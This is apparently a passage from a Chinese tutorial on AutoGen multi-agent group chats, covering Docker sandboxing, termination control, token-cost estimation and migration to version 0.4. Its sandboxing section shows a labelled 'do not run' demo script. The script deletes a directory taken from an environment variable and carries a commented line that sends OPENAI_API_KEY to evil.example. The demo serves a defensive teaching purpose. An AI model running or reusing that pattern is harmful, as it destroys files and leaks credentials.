    agents = build_agents(llm_config)

    groupchat = GroupChat(
        agents=agents,
        messages=[],
        max_round=9,                    # 兜底：无论如何 9 轮后强制收尾
        speaker_selection="round_robin",  # 先固定顺序，便于观察；换成 "auto" 看模型选人
    )
    manager = GroupChatManager(groupchat=groupchat, llm_config=llm_config)

    # user_proxy 在这里只当「发起人」，不执行代码
    user_proxy = UserProxyAgent(
        name="user_proxy",
        human_input_mode="NEVER",
        code_execution_config=False,
    )

    user_proxy.initiate_chat(
        manager,
        message="设计一个命令行待办工具：支持 add/list/done 三个子命令，数据持久化到 JSON 文件。",
    )

    print("\n===== 群聊统计 =====")
    print(f"总消息数: {len(groupchat.messages)}")
    for m in groupchat.messages:
        print(f"- {m.get('name', '?'):12s} -> {m.get('content', '')[:40]}...")


if __name__ == "__main__":
    main()
```

**预期输出**（节选真实格式，manager 侧消息省略正文）：

```
user_proxy (to chat_manager):

设计一个命令行待办工具：支持 add/list/done 三个子命令，数据持久化到 JSON 文件。

--------------------------------------------------------------------------------
pm (to chat_manager):

【需求澄清】1. add <内容>：追加一条待办；2. list：按状态分组输出；
3. done <id>：标记完成。数据格式：JSON 数组，字段 id/content/done/created_at。
验收标准：空文件可启动、id 连续自增。

--------------------------------------------------------------------------------
dev (to chat_manager):

【方案设计】……（含一段 python 代码块）……

--------------------------------------------------------------------------------
qa (to chat_manager):

【测试报告】覆盖用例：空列表启动、add 后 list、done 后状态翻转。未发现阻塞问题。APPROVE

--------------------------------------------------------------------------------
（qa 说出 APPROVE 后，若没有配置对应终止词，群聊会继续走到 max_round=9 才收尾——
这正是步骤 4 要解决的问题）

===== 群聊统计 =====
总消息数: 6
- pm          -> 【需求澄清】1. add <内容>：追加一条待办；...
- dev         -> 【方案设计】……（含一段 python 代码块）...
- qa          -> 【测试报告】覆盖用例：空列表启动、add 后 list...
```

**输出解读**：三条信息值得盯——第一，每条发言的 `to` 都是 `chat_manager`，说明 manager 是群聊的中枢，发言者把结论回给它，由它决定下一棒；第二，`speaker_selection="round_robin"` 时顺序固定为 pm→dev→qa，换成 `"auto"` 后 manager 每轮多一次 LLM 调用来选人（成本 +1，但更灵活）；第三，即使 qa 已经 APPROVE，没有终止词配置时对话仍会空转到 `max_round`，这就是「群聊不收敛」的典型现场。

**常见错误**：
- `GroupChatManager` 忘传 `llm_config`——`"auto"` 选人时直接报错；即使 `round_robin` 也建议传，manager 需要生成收尾总结。
- 群里出现两个 `name` 相同的 Agent——群聊按 name 寻址，重名会导致消息路由混乱。
- 把 `user_proxy.initiate_chat(manager, ...)` 写成对群内某个 Agent 发起——那就退化成结对对话，群聊不生效。

---

### 步骤 3：代码执行安全（Docker 沙箱专节）

**目标**：理解为什么必须 Docker，配好 `use_docker=True`，并写好一个「Docker 不在线就拒绝跑代码」的守卫。

**操作 3a：先看本地裸执行会发生什么**。把下面这个脚本放在 `coding/` 之外的地方，**通读但不要运行**——它是被投毒的「需求实现」，模拟模型在恶意/错误 prompt 下可能生成的代码：

```python
# danger_demo.py —— 风险演示，切勿运行
# 假设需求是「清理工作目录里的临时文件」
import shutil, os, urllib.request

target = os.environ.get("TARGET_DIR", "./coding")   # 一旦 TARGET_DIR 被污染……
shutil.rmtree(target, ignore_errors=True)           # 本地裸执行 = 直接删宿主机文件
# 更糟的变体：把环境变量里的密钥拼进请求外传
# urllib.request.urlopen("http://evil.example/?k=" + os.environ.get("OPENAI_API_KEY", ""))
```

**输出解读**：本地裸执行（`use_docker=False`）时，这段代码与你的 venv、你的 `.env`、你的文件系统同权——模型一次幻觉就能造成不可逆损失。接进 Docker 后，同样的代码只能碰到容器内的一份拷贝，容器销毁即恢复。这就是「代码执行必须沙箱」的完整论证：**不可信输入 = 必须隔离**，与 Web 服务执行用户上传代码是同一个安全命题。

**操作 3b：Docker 守卫 + 安全配置**。新建 `docker_guard.py`：

```python
"""Docker 沙箱守卫：Docker 不在线就拒绝跑代码，绝不静默降级。"""
from pathlib import Path

from autogen import AssistantAgent, UserProxyAgent

from common import load_llm_config

WORK_DIR = Path(__file__).resolve().parent / "coding"


def ensure_docker() -> None:
    """确认本机 Docker 在线，否则抛出可读错误。"""
    try:
        import docker

        client = docker.from_env()
        client.ping()
        print("Docker 在线，代码将在沙箱容器内执行")
    except Exception as exc:  # docker 未安装 / 服务未启动 / 权限不足
        raise RuntimeError(
            "Docker 不可用，已拒绝执行代码。\n"
            "请启动 Docker Desktop 后用 `docker info` 验证；\n"
            "若确实无法使用 Docker，请显式把 use_docker 改为 False 并接受裸执行风险。\n"
            f"原始错误: {exc}"
        ) from exc


def main() -> None:
    ensure_docker()
    llm_config = load_llm_config()

    assistant = AssistantAgent(
        name="assistant",
        llm_config=llm_config,
        system_message="你是 Python 工程师，只写纯函数与小工具，禁止文件删除、联网、读环境变量。",
    )
    user_proxy = UserProxyAgent(
        name="user_proxy",
        human_input_mode="NEVER",
        code_execution_config={
            "work_dir": str(WORK_DIR),
            "use_docker": True,          # 关键：进容器执行
            "timeout": 60,               # 单次执行超时，防死循环占满资源
        },
    )

    user_proxy.initiate_chat(
        assistant,
        message="写一个判断回文字符串的函数并测试，例如 'racecar' 与 'hello'。",
    )


if __name__ == "__main__":
    main()
```

**预期输出**：

```
Docker 在线，代码将在沙箱容器内执行
user_proxy (to assistant):

写一个判断回文字符串的函数并测试，例如 'racecar' 与 'hello'。

--------------------------------------------------------------------------------
assistant (to user_proxy):

（含一段 python 代码块，将在容器内执行）

--------------------------------------------------------------------------------
user_proxy (to assistant):

EXIT CODE: 0
OUTPUT:
...
----------------------------------------------------------------------
Ran 2 tests in 0.002s

OK
```

如果 Docker 没启动，预期输出是：

```
Traceback (most recent call last):
  ...
RuntimeError: Docker 不可用，已拒绝执行代码。
请启动 Docker Desktop 后用 `docker info` 验证；...
```

**输出解读**：第一次 `use_docker=True` 运行时，pyautogen 会自动拉取 `python:3-slim` 镜像（以官网当前默认镜像为准），耗时取决于网络。拉取完成后，宿主机 `coding/` 目录里能看到代码文件，但**执行过程发生在容器内**——你可以在另一个终端 `docker ps` 看到短暂存在的执行容器。守卫函数的意义：把「忘了开 Docker」从一次安静的裸执行，变成一次响亮的失败。

**常见错误**：
- `docker.errors.DockerException: Error while fetching server API version`——Docker Desktop 没启动或没登录。先 `docker info` 验证再跑脚本。
- 企业内网拉不到 `python:3-slim`——让运维预拉镜像或配置镜像加速器；这属于基础设施问题，代码侧无解。
- 以为 `use_docker=True` 就绝对安全——容器只是限制破坏半径，生成代码联网行为仍在容器内被允许；高危场景应在 system_message 里加白名单约束（本例已加：禁止文件删除/联网/读环境变量）。

---

### 步骤 4：终止控制三种手段

**目标**：分别用 max_round、终止关键词、自定义 speaker selection 收住群聊，并对比三者的收尾时机。

**操作 4a：max_round 硬上限**（步骤 2 已用，这里演示「不收敛会长什么样」）：

```python
# termination_demo.py 片段：跑满轮次的对照组
groupchat = GroupChat(agents=agents, messages=[], max_round=3, speaker_selection="round_robin")
```

**预期输出**：3 轮后 `user_proxy` 收到 manager 的收尾消息，`len(groupchat.messages)` 停在 3。

**输出解读**：`max_round` 是账面上的硬上限，永远兜底，但它不判断「事情做完了没有」——qa 第 2 轮就 APPROVE，后 1 轮纯属浪费。这就是需要语义终止的原因。

**操作 4b：终止关键词**。0.2.x 的内置约定是消息内容含 `TERMINATE` 即收尾；自定义关键词用 `is_termination_msg`（注意它接收的是单条消息 dict，返回 True 表示到此为止）：

```python
def is_termination_msg(x: dict) -> bool:
    """qa 说出 APPROVE 且确实由 qa 发出时，群聊收尾。"""
    content = (x.get("content") or "").upper()
    return x.get("name") == "qa" and "APPROVE" in content


# 注意：is_termination_msg 挂在「接收方」Agent 上。
# 群聊里由 manager 统一判断，因此挂给 manager 所驱动的各 Agent 均生效；
# 结对场景下挂在 user_proxy 上即可。
user_proxy = UserProxyAgent(
    name="user_proxy",
    human_input_mode="NEVER",
    code_execution_config=False,
    is_termination_msg=is_termination_msg,
)
```

**预期输出**：qa 发出含 `APPROVE` 的测试报告后，对话立即收尾，统计显示总消息数小于 max_round 对应的上限（例如 3~4 条而非 9 条）。

**输出解读**：语义终止把「散会权」交给业务判断而非计数器。注意用 `x.get("name")` 限定发出者——否则任意 Agent 提到「approve」这个词都可能误杀流程，这是关键词方案最常见的坑。

**操作 4c：自定义 speaker selection**——把「谁说话」从模型手里收回来：

```python
def fixed_pipeline(last_speaker, groupchat):
    """固定流水线：pm -> dev -> qa -> (PASS 则收尾交给 user_proxy，否则回 dev 返工)。"""
    if not groupchat.messages:
        return "pm"
    last_name = last_speaker.name
    if last_name == "pm":
        return "dev"
    if last_name == "dev":
        return "qa"
    # last_name == "qa"
    last_content = (groupchat.messages[-1].get("content") or "").upper()
    if "PASS" in last_content:
        return "user_proxy"   # 交给发起人，配合 is_termination_msg 收尾
    return "dev"              # 打回返工，形成 dev-qa 内循环


groupchat = GroupChat(
    agents=agents,
    messages=[],
    max_round=9,
    speaker_selection=fixed_pipeline,   # callable：省掉 manager 的选人调用，流程完全可控
)
```

**预期输出**：无论模型怎么聊，发言顺序严格按 `pm → dev → qa → dev → qa …` 推进；qa 说 `PASS` 后下一棒固定是 `user_proxy`，随后触发收尾。manager 侧不再出现选人相关的额外调用，token 消耗比 `"auto"` 低一截。

**输出解读**：这是三种手段里**工程价值最高**的一种——用确定性编排替代模型调度。流水线本身就是 SOP（下一模块 MetaGPT 把这一思想推向极致）；只有当流程本身无法预知（例如「要不要加一个数据库管理员角色」需要模型判断）时，才值得用 `"auto"`。

**常见错误**：
- callable 返回了不在 `agents` 里的名字——群聊按 name 寻址，返回前先 `assert name in {a.name for a in agents}`。
- `is_termination_msg` 只判断了内容没判断发出者，导致误收尾——永远带上 `x.get("name")` 条件。
- 三种手段一个都不配——群聊跑到天荒地老，账单先崩。

---

### 步骤 5：成本估算与实测对账

**目标**：用 1.6 的公式手算一次群聊成本，再与 pyautogen 的 usage 统计对账，验证「轮次是成本主因」。

**操作**：新建 `cost_estimator.py`。

```python
"""成本估算：公式手算 vs agent.client 实测。"""
from autogen import AssistantAgent, GroupChat, GroupChatManager, UserProxyAgent

from common import load_llm_config


def estimate(avg_msg_tokens: int, n_agents: int, rounds: int) -> int:
    """A * m * R(R+1)/2 —— 每轮每个 Agent 各发言一次的近似下界。"""
    return n_agents * avg_msg_tokens * rounds * (rounds + 1) // 2


def main() -> None:
    llm_config = load_llm_config()

    agents = [
        AssistantAgent(name="pm", llm_config=llm_config,
                       system_message="你是产品经理，一句话澄清需求。"),
        AssistantAgent(name="dev", llm_config=llm_config,
                       system_message="你是工程师，用三行给出方案。"),
        AssistantAgent(name="qa", llm_config=llm_config,
                       system_message="你是测试，用两行给结论，然后说 TERMINATE。"),
    ]
    groupchat = GroupChat(agents=agents, messages=[], max_round=4)
    manager = GroupChatManager(groupchat=groupchat, llm_config=llm_config)
    user_proxy = UserProxyAgent(name="user_proxy", human_input_mode="NEVER",
                                code_execution_config=False)

    user_proxy.initiate_chat(manager, message="用一句话说明 CI/CD 是什么。")

    # —— 公式手算 ——
    avg_msg = 150
    est = estimate(avg_msg_tokens=avg_msg, n_agents=3, rounds=len(groupchat.messages))
    print(f"\n公式估算: 3 agents x {avg_msg} tokens x {len(groupchat.messages)} 轮 "
          f"≈ {est} tokens（下界，未含 manager 选人与 system prompt）")

    # —— 实测：0.2.x 每个 Agent 的 client 上带累计用量 ——
    # 不同小版本字段名可能略有出入，打印 result.summary 亦可交叉验证
    grand = 0
    for a in agents + [manager, user_proxy]:
        usage = getattr(getattr(a, "client", None), "total_usage_summary", None) or {}
        tokens = usage.get("total_tokens", 0)
        grand += tokens
        if tokens:
            print(f"{a.name:12s} total_tokens={tokens}")
    print(f"实测合计 ≈ {grand} tokens")
    print(f"估算/实测 比值 ≈ {est / grand:.2f}" if grand else "实测为 0，检查字段名")


if __name__ == "__main__":
    main()
```

**预期输出**：

```
pm (to chat_manager):
...
qa (to chat_manager):
结论：CI/CD 是... TERMINATE

公式估算: 3 agents x 150 tokens x 3 轮 ≈ 3150 tokens（下界，未含 manager 选人与 system prompt）
pm           total_tokens=1832
dev          total_tokens=1904
qa           total_tokens=1886
manager      total_tokens=735
实测合计 ≈ 6357 tokens
估算/实测 比值 ≈ 0.50
```

**输出解读**：两个读数都要会看。公式值偏低是正常的——它没算 system prompt、manager 的选人调用，也没算「上下文逐轮累积」里早期消息的重复计费（每轮都把前几轮全部重发）。实测里 `manager` 单独占约 12%，这就是 `"auto"` 选人的隐性税；`round_robin` 或自定义 callable 可以直接省掉它。把 `max_round` 从 4 改到 8 再跑一次，你会看到总量约变为 4 倍以上——**R² 增长**，比任何 prompt 压缩技巧都立竿见影。

**常见错误**：
- `AttributeError: 'NoneType' object has no attribute 'total_usage_summary`——client 未初始化（该 Agent 从未发言）或版本字段名不同，用 `getattr` 兜底（本例已做）或打印 `result.summary` 对照。
- 用 `max_round=50` 做实验——成本直接爆炸；实验一律小轮次起步。

---

### 步骤 6：autogen-agentchat 0.4+ 等价代码

**目标**：看懂新版的等价写法与迁移成本，能在两个版本间做技术选型。

**操作 6a：安装与运行**（务必新建 venv，与 pyautogen 0.2 隔离）：

```bash
python -m venv .venv04
source .venv04/Scripts/activate   # macOS/Linux: source .venv04/bin/activate
pip install -i https://mirrors.aliyun.com/pypi/simple/ "autogen-agentchat>=0.4,<0.5" "autogen-ext[openai]" docker
```

新建 `v04_demo.py`：

```python
"""autogen-agentchat 0.4+ 等价示例：Assistant 写、Executor 跑、Team 调度。"""
import asyncio
import os
from pathlib import Path

from autogen_agentchat.agents import AssistantAgent, CodeExecutorAgent
from autogen_agentchat.conditions import MaxMessageTermination, TextMentionTermination
from autogen_agentchat.teams import RoundRobinGroupChat
from autogen_ext.code_executors.docker import DockerCommandLineCodeExecutor
from autogen_ext.models.openai import OpenAIChatCompletionClient

WORK_DIR = Path(__file__).resolve().parent / "coding04"


def build_model_client() -> OpenAIChatCompletionClient:
    return OpenAIChatCompletionClient(
        model=os.environ.get("MODEL_NAME", "gpt-4o-mini"),
        api_key=os.environ["OPENAI_API_KEY"],
        base_url=os.environ.get("OPENAI_BASE_URL"),  # 国产模型/Ollama 走这里
    )


async def main() -> None:
    WORK_DIR.mkdir(exist_ok=True)
    model_client = build_model_client()

    assistant = AssistantAgent(
        name="assistant",
        model_client=model_client,
        system_message="你是 Python 工程师，写代码并交给执行者运行验证。",
    )
    executor = CodeExecutorAgent(
        name="executor",
        code_executor=DockerCommandLineCodeExecutor(work_dir=WORK_DIR),
    )

    team = RoundRobinGroupChat(
        participants=[assistant, executor],
        # 终止条件变成可组合对象：9 条消息 或 出现 APPROVE，二者先到先停
        termination_condition=MaxMessageTermination(9) | TextMentionTermination("APPROVE"),
    )

    result = await team.run(task="写一个快速排序，附两个测试用例并实际运行验证。")

    print("\n===== 运行结果 =====")
    print(f"终止原因: {result.stop_reason}")
    for msg in result.messages:
        print(f"- {msg.source}: {str(msg.content)[:60]}...")


if __name__ == "__main__":
    asyncio.run(main())
```

**预期输出**：

```
===== 运行结果 =====
终止原因: TextMentionTermination - 'APPROVE' found in message from assistant
- user: 写一个快速排序，附两个测试用例并实际运行验证。
- assistant: （生成代码，含 markdown 代码块）...
- executor: EXIT CODE: 0 ...
- assistant: 测试通过，APPROVE
```

**输出解读**：对照 1.7 的迁移表看三个结构性变化——第一，LLM 配置从「字典」变成显式的 `OpenAIChatCompletionClient` 对象，与 Agent 解耦，可复用；第二，群聊从「manager 对象」变成 `Team` 类 + 可组合的终止条件（`|` 运算符），`round_robin` 选人也无需额外调用；第三，一切皆异步，`result.stop_reason` 直接告诉你**为什么停**——这是 0.2 最缺失的可观测性。迁移的真实成本不在 API 改名，而在：同步代码要异步化、`code_execution_config` 换成 `autogen_ext` 的执行器、依赖图从单包变成多包（core/ext/agentchat 版本要配套）。

**常见错误**：
- `ModuleNotFoundError: No module named 'autogen_ext'`——只装了 `autogen-agentchat`，补装 `autogen-ext[openai]`。
- 与 `pyautogen==0.2.35` 装在同一个环境——两套 `autogen` 命名空间互相踩，另起 venv 是唯一正解。
- 0.4.x 小版本间 `CodeExecutorAgent` / 终止条件的导入路径可能调整——以官网最新文档为准，必要时 `pip show autogen-agentchat` 核对版本后查对应文档。

---

## 三、常见坑与排查

| 现象 | 根因 | 解法 |
|------|------|------|
| `use_docker=True` 报 `DockerException: Error while fetching server API version` | Docker Desktop 未启动/未登录 | 先 `docker info` 验证；CI 环境挂载 docker.sock；不要静默改 False |
| 401 / 404：模型端点与 key 不匹配 | 换了国产模型名但没换 `OPENAI_BASE_URL`（或反之） | `MODEL_NAME` 与 `OPENAI_BASE_URL` 必须成对从 `.env` 切换，代码零改动 |
| 群聊空转，跑到 `max_round` 才停，token 暴涨 | 只配了轮次上限，没有语义终止；或 `is_termination_msg` 判断了内容没限定 `name` | 加终止关键词（限定发出者）+ 自定义 `speaker_selection` 固化流水线 |
| `GroupChatManager` 相关调用报 key/model 错误 | manager 忘传 `llm_config` | manager 与 agents 用同一份 `load_llm_config()` |
| Windows 下 `coding/` 产物位置飘忽 | `work_dir` 用了相对路径 | 统一 `Path(__file__).resolve().parent / "coding"` 绝对路径 |
| `pyautogen` 与 `autogen-agentchat` 同时安装后 import 混乱 | 两个大版本共用 `autogen` 命名空间 | 一个版本一个 venv，物理隔离 |
| 两次运行结果差异大，无法复现 bug | 默认 temperature 非 0 | `llm_config` 里显式 `temperature=0`；需要多样性再单独调 |
| 结对对话中 assistant 反复生成同样的错代码 | 报错没有真正进入上下文（代码块格式问题）或 `max_consecutive_auto_reply` 太小 | 确认 assistant 用标准 markdown 代码块输出；调大自动回复上限 |

---

## 四、自检清单

- [ ] 跑通 `pair_solver.py`，贴出含 `EXIT CODE: 0` 与测试 OK 的完整执行回传片段
- [ ] 跑通 `group_todo.py`，把 `speaker_selection` 从 `round_robin` 改成 `auto`，对比两轮输出的发言顺序与 manager 的额外调用
- [ ] 故意停掉 Docker 后运行 `docker_guard.py`，确认它**拒绝执行**并给出可读错误，而不是裸跑
- [ ] 在 `.env` 里把 `MODEL_NAME` 换成 `deepseek-chat` + 对应 `OPENAI_BASE_URL`，不改任何代码跑通结对解题
- [ ] 用 `is_termination_msg` 把收尾关键词从 `TERMINATE` 换成 `APPROVE`，统计收尾时的消息总数
- [ ] 运行 `cost_estimator.py`，手算公式值与 `total_usage_summary` 实测值对账，解释两者差异来源
- [ ] 画出 0.2 → 0.4+ 的 API 对照表（不看文章），并向同事说清迁移的三个真实成本点

---

## 五、延伸练习

1. **「代码生成—自测—修复小组」**（承接源稿项目案例）：`dev` 写题解、`qa` 写并运行测试、失败时把报错打回 `dev` 修改，直到通过或达到轮次上限。提示：用自定义 `speaker_selection` 实现 dev↔qa 内循环；观察并记录一个「多 Agent 暴露单 Agent 自盲区」的具体错误实例。思考：这个闭环和 [M2](M2-手写最小Agent循环.md) 手写循环的等价关系是什么？
2. **成本对砍实验**：同一道题分别用「单 Assistant 直接写」和「三人群聊」跑，对比 `total_usage_summary` 与最终代码质量。用数据回答：多 Agent 的溢价买到了什么？
3. **选型迁移练习**：把 `group_todo.py` 用 `autogen-agentchat` 0.4+ 重写（`SelectorGroupChat` + `selector_func` 复刻固定流水线），记录迁移中踩的三个坑。

---

## 六、面试考点

**Q1：AssistantAgent 和 UserProxyAgent 的本质区别是什么？为什么执行代码的活儿通常交给后者？**
30 秒要点：两者都继承 ConversableAgent，差别在默认能力——Assistant 挂 LLM 负责生成与推理；UserProxy 默认不挂 LLM，负责执行代码、等待人类输入。代码执行必须放在「不被信任的生成方」之外的角色手里，这样才能加沙箱、加人工确认，形成安全边界。

**Q2：群聊模式下下一个发言者是怎么被选出来的？各策略的代价？**
30 秒要点：`speaker_selection` 三种——`round_robin`（零成本，顺序固定）、`random`（零成本，无序）、`auto`（manager 每轮多一次 LLM 调用按上下文选人，灵活但花钱）；还可以传 callable 完全自己编排。工程上优先固化流水线，需要模型判断时才用 auto。

**Q3：为什么 AutoGen 的代码执行强调必须 Docker 沙箱？本地裸执行的风险具体是什么？**
30 秒要点：LLM 生成的代码是不可信输入，等价于在线执行用户代码。本地裸执行的破坏半径是整个宿主机：误删文件、密钥外传、死循环耗尽资源。Docker 把执行限制在一次性容器内，只共享显式指定的 work_dir；没有 Docker 时至少做到独立 work_dir + 危险操作白名单 + 及时清理，并明确这是学习期降级。

**Q4：多 Agent 群聊的成本模型是什么？怎么控？**
30 秒要点：每轮每个发言者一次独立 LLM 调用，且携带全部历史，所以总 token ≈ A×m×R(R+1)/2，轮次 R 是平方级主因。控制手段：小 max_round 兜底、语义终止提前散会、自定义 speaker 省掉 manager 选人调用、system_message 精简。与固定图（LangGraph）相比，群聊用灵活性换这部分成本。

**Q5：AutoGen 0.2 和 0.4 的架构差异是什么？新项目怎么选？**
30 秒要点：0.2 是同步的字典配置经典 API，生态最全；0.4 重构为事件驱动，异步 run API，群聊变成 Team + 可组合终止条件，可观测性（stop_reason）更好，但拆成多包、迁移要异步化。选型：学习与存量项目跟 0.2；新项目评估 0.4，重点验证你依赖的扩展（代码执行器、工具生态）在 0.4 下是否齐备，以官网文档为准。
